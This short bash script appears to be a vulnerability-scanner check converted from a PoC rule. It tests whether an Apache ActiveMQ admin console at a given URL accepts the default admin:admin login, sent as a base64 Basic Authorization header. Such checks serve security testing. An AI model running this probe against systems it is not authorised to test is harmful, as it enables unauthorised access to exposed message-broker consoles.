#!/bin/bash
# Converted from pocs\activemq-default-password.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/admin/"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/admin/" "Authorization:Basic YWRtaW46YWRtaW4="
